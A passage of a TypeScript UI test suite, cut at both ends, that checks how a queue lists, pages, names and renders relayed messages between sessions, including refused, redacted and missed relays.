    test(`one send, one row: ${row.name}`, () => {
      const drawn = getGroups(row.open, { done: thread(), relays: relayRead({ items: row.relayItems, refusals: [] }), listEnd: Infinity })
        .flatMap((group) => group.rows.map((entry) => [group.isDone === true, sendNames.get(entry.item!.sendId)]));
      assert.deepEqual(drawn, row.expected);
    });
  }

  // no gap: a read's frontier is its oldest loaded row, none once whole; a row older than the newer frontier waits undrawn
  const frontiers = [
    { name: "both reads whole → every row", done: {}, relays: {}, expected: [["refused pair_cap", 806, 412], [398, 812]] },
    { name: "the relay read has more → item rows older than its oldest send wait", done: {}, relays: { items: relays.items.filter((copy) => copy.id >= 412), nextCursor: cursorAt(240, 412) }, expected: [["refused pair_cap", 806, 412]] },
    { name: "the item read has more → relay rows older than its oldest item wait", done: { items: [ended(806, 200)], nextCursor: cursorAt(200, 806) }, relays: {}, expected: [["refused pair_cap", 806]] },
    { name: "the relay read cut its refusals → the cut holds no row back, the hole being in the refusals alone", done: {}, relays: { refusalCutAt: REFUSAL!.at }, expected: [["refused pair_cap", 806, 412], [398, 812]] },
    { name: "a cursor in a form the page does not read → its frontier holds no row back", done: {}, relays: { nextCursor: `${atMinutes(240)}:412` }, expected: [["refused pair_cap", 806, 412], [398, 812]] },
  ];
  for (const row of frontiers) {
    test(`the merge: ${row.name}`, () => assert.deepEqual(getDoneBands([], { done: doneRead(row.done), relays: relayRead(row.relays) }), row.expected));
  }

  // a relay is in scope by either end, a refusal too (the relay read takes the ticks as sessionIds and matches either end)
  const ticks = [
    { name: "only the sender ticked shows its relay", ids: [FIXTURE_SESSION_IDS.quartz], expected: [[412]] },
    { name: "only one of its recipients ticked shows it", ids: [FIXTURE_SESSION_IDS.pebble], expected: [[412]] },
    { name: "a third session ticked hides it", ids: [FIXTURE_SESSION_IDS.atrium], expected: [[398]] },
    { name: "a refusal shows by its sender, beside a relay to that session", ids: [FIXTURE_SESSION_IDS.harbor], expected: [["refused pair_cap"], [398]] },
  ];
  for (const row of ticks) {
    test(`ticks: ${row.name}`, () => assert.deepEqual(getDoneBands([], { done: thread(), relays: relayRead() }, row.ids), row.expected));
  }

  test("a send with one copy redacted is one In delivery row holding the open list's copy and the relay read's redacted one", () => {
    const [redacted] = relays.items.filter((copy) => copy.id === 415);
    const other = { ...redacted!, id: 416, session: withKey({ ...redacted!.session, id: FIXTURE_SESSION_IDS.meadow, sessionIdPrefix: FIXTURE_SESSION_IDS.meadow.slice(0, 8), name: "meadow" }), relay: { ...redacted!.relay!, redaction: null } };
    const open = getGroups([other], { done: thread(), relays: relayRead({ items: [redacted, other], refusals: [] }) }).filter((group) => !group.isDone);
    assert.deepEqual(open.map((group) => group.rows.map((row) => (row.copies as Array<{ id: number }>).map((copy) => copy.id))), [[[415, 416]]]);
  });

  const cellOf = (tree: RenderedNode, name: string) => {
    const [cell] = byClass(tree, name);
    return cell === undefined ? null : collectText(cell).replace(/\s+/g, " ").trim();
  };
  const getDoneRowShape = (tree: RenderedNode) => {
    const [row] = findNodes(tree, (node) => node.props?.role === "option");
    return {
      id: cellOf(tree, "queue-row-id"), who: cellOf(tree, "queue-row-name"), isMarked: byClass(tree, "queue-row-mark").length === 1, title: cellOf(tree, "queue-row-title"), tag: cellOf(tree, "queue-row-tag"), fact: cellOf(tree, "queue-row-fact"),
      badges: findNodes(tree, (node) => node.props?.atom === "Badge").length,
      label: String(row?.props["aria-label"]).replace(/, (sent )?\S+ ago$/, ""), tip: row?.props.title ?? null,
    };
  };

  // how a Done relay ended (layout §1, §5): plain words in its tag column, said after its title in its accessible name; its fact Relay
  const sendOf = (sendId: string | null) => relays.items.filter((copy) => copy.sendId === sendId);
  const [RECEIVED, FORWARDED] = [sendOf(relays.items.find((copy) => copy.id === 398)!.sendId), sendOf(relays.items.find((copy) => copy.id === 412)!.sendId)];
  const lapse = (copy: (typeof relays.items)[number]) => ({ ...copy, status: "withdrawn", deliveredAt: null, relay: { ...copy.relay!, lapsedAt: atMinutes(60) } });
  const endings = [
    {
      name: "every copy received reads Received", copies: RECEIVED,
      shape: { who: "atrium", isMarked: true, title: `→ harbor ${RECEIVED[0]!.title}`, tag: "Received", fact: "Relay", badges: 0, label: `Relay from atrium (self-named) to harbor: ${RECEIVED[0]!.title}, received`, tip: "Relay" },
    },
    {
      name: "of several, some lapsed reads how many, and a relay passed on says its hop", copies: FORWARDED,
      shape: { who: "quartz", isMarked: true, title: `→ 2 sessions ${FORWARDED[0]!.title}`, tag: "1 lapsed", fact: "Relay", badges: 0, label: `Relay from quartz (self-named) to 2 sessions: ${FORWARDED[0]!.title}, 1 lapsed, passed on, hop 1`, tip: "Relay · passed on, hop 1" },
    },
    {
      name: "every copy lapsed reads Lapsed", copies: FORWARDED.map(lapse),
      shape: { who: "quartz", isMarked: true, title: `→ 2 sessions ${FORWARDED[0]!.title}`, tag: "Lapsed", fact: "Relay", badges: 0, label: `Relay from quartz (self-named) to 2 sessions: ${FORWARDED[0]!.title}, lapsed, passed on, hop 1`, tip: "Relay · passed on, hop 1" },
    },
  ];
  for (const row of endings) {
    test(`a Done relay's row: ${row.name}`, () => {
      const tree = render("QueueRowQ", { row: { id: row.copies[0]!.id, item: row.copies[0], copies: row.copies, isDone: true }, isSelected: false, cols: ["tag", "fact"], view: { isNameShown: true, isAccountShown: false, tabStopId: null }, onSelect: () => undefined, onOrder: () => undefined });
      const number = `#${row.copies[0]!.id}`;
      assert.deepEqual(getDoneRowShape(tree), { ...row.shape, id: number, label: `${number}, ${row.shape.label}` });
    });
  }

  // a refused relay's row (layout §1, §5): its sender, `→` its recipients and the reason's name; a name by id prefix from the loaded relays, else the rail's rows, else the id
  const HARBOR = FIXTURE_SESSION_IDS.harbor.slice(0, 8);
  const MEADOW = FIXTURE_SESSION_IDS.meadow.slice(0, 8);
  const railRows = [withKey({ sessionIdPrefix: HARBOR, name: "harbor", isNameRegistered: true, cwdTail: "Users/owner" }), withKey({ sessionIdPrefix: MEADOW, name: "meadow", isNameRegistered: true, cwdTail: "Users/owner" })];
  const startDirectoryRail = railRows.map((session) => ({ ...session, isNameRegistered: false }));
  // a send from HARBOR under the name its session registered, to a session that is not HARBOR
  const sentAs = (selfDeclaredName: string) => [{ ...FORWARDED[0]!, relay: { ...FORWARDED[0]!.relay!, sender: withSenderKey({ ...FORWARDED[0]!.relay!.sender, sessionIdPrefix: HARBOR, selfDeclaredName }) } }];
  // every registered name is the session's own writing → marked, the recipient bare in the title cell and in words in the accessible name
  const BOTH_NAMED = { who: "harbor", isMarked: true, title: "→ meadow Too many to one session", label: "Refused relay from harbor (self-named) to meadow (self-named): Too many to one session" };
  const refusedRows = [
    { name: "named by the loaded relays", refusal: REFUSAL, items: relays.items, rail: [], shape: BOTH_NAMED },
    { name: "named by the rail's rows when no loaded relay names them", refusal: REFUSAL, items: [], rail: railRows, shape: BOTH_NAMED },
    { name: "named by the rail's start-directory names → no mark", refusal: REFUSAL, items: [], rail: startDirectoryRail, shape: { who: "harbor", isMarked: false, title: "→ meadow Too many to one session", label: "Refused relay from harbor to meadow: Too many to one session" } },
    { name: "named by neither → its ids", refusal: REFUSAL, items: [], rail: [], shape: { who: HARBOR, isMarked: false, title: `→ ${MEADOW} Too many to one session`, label: `Refused relay from ${HARBOR} to ${MEADOW}: Too many to one session` } },
    { name: "named only by a loaded relay's sender name", refusal: REFUSAL, items: sentAs("harbor"), rail: railRows.slice(1), shape: BOTH_NAMED },
    {
      name: "the rail's read of a name wins where a loaded relay's read differs, and that relay's name copying the recipient's shows both ids", refusal: REFUSAL, items: sentAs("meadow"), rail: railRows,
      shape: { who: "harbor", isMarked: true, title: `${HARBOR} → meadow ${MEADOW} Too many to one session`, label: `Refused relay from harbor (self-named) · ${HARBOR} to meadow (self-named) · ${MEADOW}: Too many to one session` },
    },
    { name: "to several → their count", refusal: { ...REFUSAL!, recipientIdPrefixes: [MEADOW, HARBOR] }, items: relays.items, rail: [], shape: { who: "harbor", isMarked: true, title: "→ 2 sessions Too many to one session", label: "Refused relay from harbor (self-named) to 2 sessions: Too many to one session" } },
    { name: "to no resolvable session → the unknown count", refusal: { ...REFUSAL!, reason: "sender_cap", recipientIdPrefixes: [], unresolvedCount: 1 }, items: relays.items, rail: [], shape: { who: "harbor", isMarked: true, title: "→ 1 unknown recipient Too many from one session", label: "Refused relay from harbor (self-named) to 1 unknown recipient: Too many from one session" } },
  ];
  for (const row of refusedRows) {
    test(`a refused relay's row: ${row.name}, Refused its tag and Relay its fact, no badge, the tip its Done relay siblings carry, its number cell empty`, () => {
      const { queue } = buildQueue({ relays: { thread: thread({ items: row.items }) }, sessions: { region: { data: { sessions: row.rail } } } });
      const [group] = call<unknown[]>("getDoneGroupsQ", [call("getRefusalRowQ", row.refusal)]);
      const shape = getDoneRowShape(render("QueueGroupQ", { group, queue, view: { isNameShown: true, isAccountShown: false, tabStopId: null } }));
      assert.deepEqual(shape, { ...row.shape, id: "", tag: "Refused", fact: "Relay", badges: 0, tip: "Relay" });
    });
  }

  const FAILURE = { sentence: "The queue could not be read.", next: "Retry.", detail: "503" };
  const endOf = (done: Record<string, unknown>, relayThread: Record<string, unknown>) => {
    const { queue, calls } = buildQueue();
    const reads = { done: { ...queue.done, thread: done }, relays: { ...queue.relays, thread: relayThread } };
    const groups = getGroups([], { done, relays: relayThread });
    const tree = render("ListEndQ", { queue: { ...withList(queue, []), ...reads, groups } });
    for (const button of findNodes(tree, (node) => node.type === "button")) (button.props.onClick as (() => void) | undefined)?.();
    return { more: getPlain(calls), text: collectText(tree).replace(/\s+/g, " ") };
  };
  const manyEnded = Array.from({ length: 199 }, (_, index) => ended(index + 1, index + 1));
  // the fixture's refusal at 2026-11-13 12:00 KST is the oldest the cut page listed
  const CUT_LINE = "⚠ Refusals before Nov 13 12:00 not listed.";
  const ends = [
    { name: "the item read's frontier is newer → Show more reads the item read", done: doneRead({ items: [ended(806, 200)], nextCursor: cursorAt(200, 806) }), relays: relayRead({ nextCursor: cursorAt(1620, 398) }), expected: { more: [["moreDone"]], text: "Show more" } },
    { name: "the relay read's frontier is newer → Show more reads the relay read", done: doneRead({ nextCursor: cursorAt(1800, 812) }), relays: relayRead({ items: relays.items.filter((copy) => copy.id >= 412), nextCursor: cursorAt(240, 412) }), expected: { more: [["moreRelays"]], text: "Show more" } },
    { name: "200 Done rows across both reads with more behind them → only the newest show", done: thread({ items: manyEnded, nextCursor: cursorAt(199, 1) }), relays: thread({ refusals: [{ ...REFUSAL!, at: atMinutes(0) }] }), expected: { more: [], text: "Showing the 200 most recent" } },
    { name: "a send on its way counts nowhere → 199 Done rows beside it still offer Show more", done: thread({ items: manyEnded, nextCursor: cursorAt(199, 1) }), relays: thread({ items: relays.items.filter((copy) => copy.id >= 415) }), expected: { more: [["moreDone"]], text: "Show more" } },
    { name: "the relay read failed → the Done warning and a Retry that reads the relay read", done: doneRead(), relays: thread({ status: "error", error: FAILURE }), expected: { more: [["readRelays"]], text: "⚠ Done items could not be read. Retry" } },
    { name: "both reads failed → one warning, whose Retry reads both", done: thread({ status: "error", error: FAILURE }), relays: thread({ status: "error", error: FAILURE }), expected: { more: [["readDone"], ["readRelays"]], text: "⚠ Done items could not be read. Retry" } },
    { name: "the relay read cut its refusals and has more → Show more in its own place reads the relay read, then the cut line", done: doneRead(), relays: relayRead({ refusalCutAt: REFUSAL!.at, nextCursor: cursorAt(1620, 398) }), expected: { more: [["moreRelays"]], text: "Show more " + CUT_LINE } },
    { name: "the relay read cut its refusals and the item read has a cursor behind the cut → Show more in its own place reads the item read, then the cut line", done: doneRead({ items: [ended(806, 200)], nextCursor: cursorAt(200, 806) }), relays: relayRead({ refusalCutAt: REFUSAL!.at }), expected: { more: [["moreDone"]], text: "Show more " + CUT_LINE } },
    { name: "the relay read cut its refusals and both reads are whole → the cut line alone", done: doneRead(), relays: relayRead({ refusalCutAt: REFUSAL!.at }), expected: { more: [], text: CUT_LINE } },
  ];
  for (const row of ends) test(`the list's end: ${row.name}`, () => assert.deepEqual(endOf(row.done, row.relays), row.expected));

  // the relay thread pages refusals by time span: each record lands on one page, cut past the server's page bound
  const prev = { items: [], nextCursor: cursorAt(400, 1), refusals: [{ at: atMinutes(100) }, { at: atMinutes(300) }], refusalCutAt: null };
  const refusalReads = [
    { name: "a re-read takes its span's refusals and keeps the loaded ones older than its span", page: { items: [], nextCursor: cursorAt(200, 1), refusals: [{ at: atMinutes(50) }] }, before: null, isQuiet: true, expected: { refusals: [50, 300], cutAt: null } },
    { name: "a whole re-read takes every refusal from the read", page: { items: [], nextCursor: null, refusals: [{ at: atMinutes(50) }] }, before: null, isQuiet: true, expected: { refusals: [50], cutAt: null } },
    { name: "a cut re-read keeps the loaded refusals older than its oldest listed one", page: { items: [], nextCursor: cursorAt(200, 1), refusals: [{ at: atMinutes(50) }, { at: atMinutes(90) }], isRefusalListCut: true }, before: null, isQuiet: true, expected: { refusals: [50, 90, 100, 300], cutAt: null } },
    { name: "a cut first page marks the cut at its oldest listed refusal", page: { items: [], nextCursor: cursorAt(200, 1), refusals: [{ at: atMinutes(50) }, { at: atMinutes(90) }], isRefusalListCut: true }, before: null, isQuiet: false, expected: { refusals: [50, 90], cutAt: 90 } },
    { name: "an earlier page keeps the newer cut", page: { items: [], nextCursor: null, refusals: [{ at: atMinutes(500) }], isRefusalListCut: true }, before: cursorAt(400, 1), isQuiet: false, prev: { ...prev, refusalCutAt: atMinutes(90) }, expected: { refusals: [100, 300, 500], cutAt: 90 } },
  ];
  const minutesOf = (iso: string) => Math.round((FIXTURE_NOW - Date.parse(iso)) / 60_000);
  for (const row of refusalReads) {
    test(`refusal pages: ${row.name}`, () => {
      const read = call<{ refusals: Array<{ at: string }>; refusalCutAt: string | null }>("getReadThreadQ", row.prev ?? prev, row.page, row.before, row.isQuiet);
      const refusals = read.refusals.map((refusal) => minutesOf(refusal.at)).sort((left, right) => left - right);
      assert.deepEqual({ refusals, cutAt: read.refusalCutAt === null ? null : minutesOf(read.refusalCutAt) }, row.expected);
    });
  }

  // layout §2 → Refused: the fixture's pair_cap refusal, harbor (25a65a54) to meadow (fa32c7cb), 2026-11-13 12:00 KST, names from the loaded relays
  const refusedQueue = (read = relayRead(), rail: unknown[] = []) => {
    const base = buildQueue({ sessions: { region: { data: { sessions: rail } } } }).queue;
    const groups = getGroups([], { done: thread(), relays: read });
    const row = groups.flatMap((group) => group.rows).find((entry) => entry.refusal)!;
    return { queue: { ...base, relays: { ...base.relays, thread: read }, groups, sheet: call("getSheetStateQ", groups, String(row.id), null) }, row };
  };
  const flatText = (node: RenderedNode) => collectText(node).replace(/\s+/g, " ").trim();

  test("a refused row opens its own sheet and counts among the rows the sheet steps through", () => {
    const { queue, row } = refusedQueue();
    const pressed: unknown[] = [];
    const tree = render("QueueRowQ", { row, names: new Map(), isSelected: false, cols: ["tag", "fact"], view: { isNameShown: true, isAccountShown: false, tabStopId: null }, onSelect: (id: unknown) => pressed.push(id), onOrder: () => pressed.push("order") });
    (findNodes(tree, (node) => node.props?.role === "option")[0]?.props.onClick as () => void)();
    const steps = call<{ index: number }>("getStepsQ", queue.groups, row.id, -1);
    // the redacted relay on its way stands above it under In delivery; the refusal is the newest Done row
    assert.deepEqual([pressed, (queue.sheet as { kind: string; id: unknown }).kind, (queue.sheet as { id: unknown }).id, steps.index], [[row.id], "item", row.id, 1]);
  });

  test("a refused relay's sheet: the two ends in the head, the refusal and its time on the date line, the page's own title, From and To with their ids, the reason, no text", () => {
    const tree = render("QueueSheetQ", { queue: refusedQueue().queue });
    const [head] = findNodes(tree, (node) => node.type === "h2");
    const [title] = findNodes(tree, (node) => node.type === "h3");
    const body = flatText(byClass(tree, "queue-sheet-body")[0] as RenderedNode);
    assert.deepEqual(
      {
        head: flatText(head as RenderedNode), title: getLineText(title as RenderedNode), date: flatText(byClass(tree, "queue-date-line")[0] as RenderedNode),
        parts: ["From harbor (self-named) · 25a65a54", "To meadow (self-named) · fa32c7cb", "Too many to one session — harbor hit the hourly limit for meadow.", "Its text was not stored."].map((part) => body.includes(part)),
        crit: findNodes(byClass(tree, "queue-date-line")[0] as RenderedNode, (node) => node.props?.className === "text-crit").map(flatText),
      },
      { head: "Relay from harbor (self-named) → to meadow (self-named)", title: "Refused relay from harbor to meadow", date: "✕ Refused 2026-11-13 12:00 KST", parts: [true, true, true, true], crit: ["✕"] },
    );
  });

  // a refusal has no item → no queue number to show
  test("a refused relay's sheet head draws no queue number", () => {
    assert.equal(byClass(render("QueueSheetQ", { queue: refusedQueue().queue }), "queue-sheet-id").length, 0);
  });

  // a line that draws a session's id beside its name adds no second copy of it; the sentences name each end once, its mark left to the head and the rows
  test("a refused relay's sheet between two sessions whose names copy each other draws each id once on its From and To lines and in its title and reason", () => {
    const tree = render("QueueSheetQ", { queue: refusedQueue(relayRead({ items: sentAs("meadow") }), railRows).queue });
    const [sides] = byClass(tree, "queue-option-sides");
    const [title] = findNodes(tree, (node) => node.type === "h3");
    const countOf = (text: string, part: string) => text.split(part).length - 1;
    const rows = flatText(sides as RenderedNode);
    assert.deepEqual(
      { ids: [countOf(rows, HARBOR), countOf(rows, MEADOW)], title: getLineText(title as RenderedNode), hasReason: flatText(tree).includes(`Too many to one session — harbor · ${HARBOR} hit the hourly limit for meadow · ${MEADOW}.`) },
      { ids: [1, 1], title: `Refused relay from harbor · ${HARBOR} to meadow · ${MEADOW}`, hasReason: true },
    );
  });

  test("a refused relay's sheet draws every (self-named) of its head and its From and To rows as the one mark element, and its title keeps each name whole", () => {
    const tree = render("QueueSheetQ", { queue: refusedQueue().queue });
    const title = findNodes(tree, (node) => node.type === "h3");
    assert.deepEqual(
      { marks: getHeadMarksShape(tree), names: ["harbor", "meadow"].map((name) => getUnbrokenShape(title, name)) },
      { marks: { classes: [SELF_MARK_CLASS], marks: 4, said: 4 }, names: [{ said: 1, whole: 1 }, { said: 1, whole: 1 }] },
    );
  });

  test("a refused relay's sheet carries the no-login sentence alone, since nothing arrived, and its foot only says when: no field, no button", () => {
    const tree = render("QueueSheetQ", { queue: refusedQueue().queue });
    const text = flatText(tree);
    const [foot] = byClass(tree, "card-foot");
    assert.deepEqual(
      [text.includes("No login: any local process can send as any session, or redact."), text.includes("sent this as its message"), flatText(foot as RenderedNode), findNodes(foot as RenderedNode, (node) => ["button", "textarea", "input"].includes(String(node.type))).length],
      [true, false, "Refused · Nov 13 12:00", 0],
    );
  });

  test("a refusal to no resolvable session names the count on its To line", () => {
    const refusal = { ...REFUSAL!, recipientIdPrefixes: [], unresolvedCount: 1 };
    const text = flatText(render("RefusedWhoQ", { refusal, names: new Map() }));
    assert.equal(text, "From 25a65a54 To → 1 recipient that matched no session");
  });

});

// spec §4.2, §9.9: a relay on its way — a row under In delivery on the list's own columns, and the list's sheet read-only
describe("a relay on its way", () => {
  const TITLE = "필드 이름이 바뀌었습니다.";
  const BODY = `${TITLE}\n초원 쪽 문서도 같은 이름으로 맞춰 주세요.`;
  const sender = withSenderKey({ sessionIdPrefix: "aca91592", profileLabel: "work", selfDeclaredName: "quartz", cwdTail: "git/quartz" });
  const NAMED = "quartz (self-named)";
  // the received relay a later one stores as its parent
  const PARENT = { id: 398, sender: withSenderKey({ ...sender, sessionIdPrefix: "e8923338", selfDeclaredName: "atrium" }), sentAt: "2026-11-18T03:00:00.000Z" };
  // one copy per recipient under one send id, as the open list returns them: answered at the send, the title the text's first line
  const buildCopies = (recipients: Array<[string, Record<string, unknown>]>, facts: Record<string, unknown> = {}) =>
    recipients.map(([name, overrides], index) => buildItem({
      id: 412 + index, kind: "relay", title: TITLE, body: BODY, options: [], status: "answered",
      askedAt: "2026-11-19T05:20:00.000Z", answeredAt: "2026-11-19T05:20:00.000Z", sendId: "relay-send-1",
      session: buildSession({ id: `5e55a0${index}0-0000-4000-8000-000000000000`, sessionIdPrefix: `5e55a0${index}0`, name, state: "live", isWaiting: true }),
      relay: { hop: 0, parent: null, sender, fetchedAt: null, redaction: null, lapsedAt: null, ...facts },
      ...overrides,
    }));
  const toMeadow = (overrides: Record<string, unknown> = {}, facts: Record<string, unknown> = {}) => buildCopies([["meadow", overrides]], facts);
  const toThree = () => buildCopies([["meadow", { status: "delivered", deliveredAt: "2026-11-19T05:24:00.000Z" }], ["atrium", {}], ["harbor", {}]]);
  const renderRow = (copies: Array<{ id: number }>, isNameShown = true, handlers: Record<string, unknown> = {}) =>
    render("QueueRowQ", { row: { id: copies[0]!.id, item: copies[0], copies }, isSelected: false, cols: ["tag", "fact"], view: { isNameShown, isAccountShown: false, tabStopId: copies[0]!.id }, onSelect: () => undefined, onOrder: () => undefined, ...handlers });
  const cellText = (tree: RenderedNode, name: string) => {
    const [cell] = byClass(tree, name);
    return cell === undefined ? null : collectText(cell).replace(/\s+/g, " ").trim();
  };
  const getRowShape = (tree: RenderedNode) => {
    const [row] = findNodes(tree, (node) => node.props?.role === "option");
    return {
      who: cellText(tree, "queue-row-name"),
      mark: cellText(tree, "queue-row-mark"),
      title: cellText(tree, "queue-row-title"),
      tags: byClass(tree, "queue-row-tag").flatMap((cell) => findNodes(cell, (node) => node.props?.atom === "Badge").map((badge) => badge.props.title)),
      fact: cellText(tree, "queue-row-fact"),
      label: String(row?.props["aria-label"]).split(", sent ")[0],
    };
  };

  const rows = [
    {
      name: "to one session it names its sender, leads its title with the recipient and reads Relay", copies: toMeadow(), isNameShown: true,
      shape: { who: "quartz", mark: "self", title: `→ meadow ${TITLE}`, tags: [], fact: "Relay", label: `#412, Relay from ${NAMED} to meadow: ${TITLE}` },
    },
    {
      name: "to several it names their count and reads received of sent", copies: toThree(), isNameShown: true,
      shape: { who: "quartz", mark: "self", title: `→ 3 sessions ${TITLE}`, tags: [], fact: "1 of 3", label: `#412, Relay from ${NAMED} to 3 sessions: ${TITLE}, 1 of 3` },
    },
    {
      name: "a copy offered no more is missed, never not received", copies: toMeadow({ status: "unacked", ...buildMisses(3) }), isNameShown: true,
      shape: { who: "quartz", mark: "self", title: `→ meadow ${TITLE}`, tags: ["1 missed"], fact: "Relay", label: `#412, Relay from ${NAMED} to meadow: ${TITLE}, 1 missed` },
    },
    {
      name: "a copy whose session does not listen is counted in the tag column", copies: toMeadow({ session: buildSession({ name: "meadow", state: "live", isWaiting: false }) }), isNameShown: true,
      shape: { who: "quartz", mark: "self", title: `→ meadow ${TITLE}`, tags: ["1 next turn"], fact: "Relay", label: `#412, Relay from ${NAMED} to meadow: ${TITLE}, 1 next turn` },
    },
    {
      name: "a redacted relay reads Text redacted where its title stood", copies: toMeadow({}, { redaction: { at: "2026-11-19T05:30:00.000Z", length: 64 } }), isNameShown: true,
      shape: { who: "quartz", mark: "self", title: "→ meadow Text redacted", tags: [], fact: "Relay", label: `#412, Relay from ${NAMED} to meadow: Text redacted` },
    },
    {
      name: "an answer at hop 0 is not called passed on, though it has a parent", copies: buildCopies([["atrium", {}]], { parent: PARENT }), isNameShown: true,
      shape: { who: "quartz", mark: "self", title: `→ atrium ${TITLE}`, tags: [], fact: "Relay", label: `#412, Relay from ${NAMED} to atrium: ${TITLE}` },
    },
  ];
  for (const row of rows) {
    test(`a relay's row: ${row.name}`, () => {
      const tree = renderRow(row.copies, row.isNameShown);
      assert.deepEqual(getRowShape(tree), row.shape);
      assert.match(String(findNodes(tree, (node) => node.props?.role === "option")[0]?.props["aria-label"]), /, sent \S+ ago$/);
    });
  }

  // one session ticked → the sender's name is cut on its own, its self mark stays whole, and the recipient and title are cut on their own
  test("with one session ticked the title cell leads with the sender's name and its self mark, each its own part before the recipient and title", () => {
    const tree = renderRow(toMeadow(), false);
    const [cell] = byClass(tree, "queue-row-title");
    const partOf = (node: unknown) => {
      const part = node as RenderedNode;
      return { className: part.props?.className, text: collectText(part).replace(/\s+/g, " ").trim(), tip: part.props?.title, isHidden: part.props?.["aria-hidden"] === "true" };
    };
    const [from, ends] = (cell?.children ?? []).filter((child) => typeof child === "object" && child !== null) as RenderedNode[];
    assert.deepEqual({
      cell: { names: byClass(tree, "queue-row-who").length, tip: cell?.props.title, parts: [from, ends].map((part) => part?.props.className) },
      from: findNodes(from!, (node) => node !== from && String(node.props?.className ?? "").startsWith("queue-row-")).map(partOf),
      ends: collectText(ends!).replace(/\s+/g, " ").trim(),
      label: getRowShape(tree).label,
    }, {
      cell: { names: 0, tip: TITLE, parts: ["queue-row-from", "queue-row-ends"] },
      from: [
        { className: "queue-row-name", text: "quartz", tip: NAMED, isHidden: false },
        { className: "queue-row-mark", text: "self", tip: "self-named", isHidden: true },
      ],
      ends: `→ meadow ${TITLE}`,
      label: `#412, Relay from ${NAMED} to meadow: ${TITLE}`,
    });
  });

  test("a redacted relay's stored text is drawn nowhere on its row or its sheet", () => {
    const copies = toMeadow({}, { redaction: { at: "2026-11-19T05:30:00.000Z", length: 64 } });
    const queue = withList(buildQueue().queue, copies);
    const sheet = render("QueueSheetQ", { queue: { ...queue, sheet: getSheet(queue.groups, "412") } });
    // every drawn string and every prop string, a prose atom's text and a title included
    const props = [...findNodes(renderRow(copies), () => true), ...findNodes(sheet, () => true)].flatMap((node) => Object.values(node.props ?? {})).filter((value) => typeof value === "string");
    const texts = [collectText(renderRow(copies)), collectText(sheet), ...props];
    assert.deepEqual(texts.filter((text) => text.includes("필드") || text.includes("초원")), []);
    assert.match(collectText(sheet), /Text redacted/);
  });

  test("a relay's row opens its sheet, never the Orders pane, and counts among the rows the sheet steps through", () => {
    const pressed: string[] = [];
    const copies = toThree();
    const [row] = findNodes(renderRow(copies, true, { onSelect: () => pressed.push("sheet"), onOrder: () => pressed.push("orders") }), (node) => node.props?.role === "option");
    (row?.props.onClick as () => void)();
    const groups = call("getGroupsQ", [buildItem({ id: 3 }), ...copies]);
    const sheet = call<{ kind: string; id: number }>("getSheetStateQ", groups, "412", null);
    const steps = call<{ index: number; count: number }>("getStepsQ", groups, 412, -1);
    assert.deepEqual([pressed, sheet.kind, sheet.id, steps.index, steps.count], [["sheet"], "item", 412, 1, 2]);
  });

  const getSheetShape = (copies: Array<{ id: number }>) => {
    const queue = withList(buildQueue().queue, copies);
    const tree = render("QueueSheetQ", { queue: { ...queue, sheet: getSheet(queue.groups, "412") } });
    const [foot] = byClass(tree, "card-foot");
    const [head] = findNodes(tree, (node) => node.type === "h2");
    const [title] = findNodes(tree, (node) => node.type === "h3");
    const [date] = byClass(tree, "queue-date-line");
    return {
      head: collectText(head as RenderedNode).replace(/\s+/g, " ").trim(),
      title: getLineText(title as RenderedNode),
      date: collectText(date as RenderedNode),
      foot: collectText(foot as RenderedNode).replace(/\s+/g, " ").trim(),
      controls: findNodes(foot as RenderedNode, (node) => ["textarea", "input"].includes(String(node.type))).length,
      buttons: findNodes(foot as RenderedNode, (node) => node.type === "button").map((node) => [collectText(node), node.props.className]),
      body: collectText(byClass(tree, "queue-sheet-body")[0] as RenderedNode).replace(/\s+/g, " "),
    };
  };
  const QUIET_REDACT = [["Redact text", "btn ghost sm"]];

  test("a relay to one session opens read-only: its two ends in the head and title, no field, and its one act a quiet Redact text at the foot's end", () => {
    const shape = getSheetShape(toMeadow());
    assert.deepEqual(
      { head: shape.head, title: shape.title, foot: shape.foot, controls: shape.controls, buttons: shape.buttons },
      { head: `Relay from ${NAMED} → to meadow`, title: "Message from quartz to meadow", foot: "Read-only. Redact text", controls: 0, buttons: QUIET_REDACT },
    );
    assert.match(shape.date, /^Not yet\s+Sent\s+2026-11-19 14:20 KST$/);
    for (const part of ["What quartz wrote", `${NAMED} sent this as its message, not yours.`, "It carries none of your authority."]) assert.ok(shape.body.includes(part), part);
    assert.doesNotMatch(shape.body, /Run in that session|Answered/);
  });

  test("a relay to several sessions reads received of sent on its sheet, its foot read-only", () => {
    const shape = getSheetShape(toThree());
    assert.deepEqual(
      { head: shape.head, title: shape.title, foot: shape.foot, controls: shape.controls },
      { head: `Relay from ${NAMED} → to 3 sessions`, title: "Message from quartz to 3 sessions", foot: "Read-only. Redact text", controls: 0 },
    );
    assert.match(shape.date, /^1 of 3 received/);
  });

  // a relay has no Remove → its line names none; offered no more to a session, no line says that it still arrives, and the foot promises nothing either way
  const LAST_MISS = "2026-11-12 13:05 KST";
  const STOPPED = { status: "unacked", ...buildMisses(3) };
  const missedRows = [
    { name: "waiting for its next delivery", copies: toMeadow(buildMisses(1)), lines: [`meadow missed a delivery of this at ${LAST_MISS}. It waits for the next try.`], isPromised: true },
    { name: "being delivered again", copies: toMeadow({ status: "delivering", ...buildMisses(2) }), lines: [`meadow missed 2 deliveries of this, the last at ${LAST_MISS}. It is being delivered again.`], isPromised: true },
    { name: "offered no more", copies: toMeadow(STOPPED), lines: [`meadow missed 3 deliveries of this, the last at ${LAST_MISS}. It is not offered again.`], isPromised: false },
    {
      name: "offered no more to one of several", copies: toThree().map((copy, index) => (index === 1 ? { ...copy, ...STOPPED } : copy)),
      lines: [`atrium missed 3 deliveries of this, the last at ${LAST_MISS}. It is not offered again.`], isPromised: false,
    },
    {
      name: "its session ended and the last delivery is over but not settled",
      copies: toMeadow({ status: "delivering", isDeliveryWindowOpen: false, ...buildMisses(1), session: buildSession({ name: "meadow", exitReason: "ended" }) }),
      lines: [`meadow missed a delivery of this at ${LAST_MISS}.`], isPromised: false,
    },
    { name: "waiting on an ended session, whose sheet names no miss", copies: toMeadow({ ...buildMisses(1), session: buildSession({ name: "meadow", exitReason: "ended" }) }), lines: [], isPromised: false },
  ];
  for (const row of missedRows) {
    test(`a missed relay's sheet: ${row.name}`, () => {
      const tree = renderSheet({ item: row.copies[0], copies: row.copies, queue: buildQueue().queue });
      const lines = findNodes(tree, (node) => node.type === "p").map(getLineText).filter((line) => line.includes(" missed "));
      const isPromised = /by itself|next try|being delivered|next turn|picks up/.test(flat(tree));
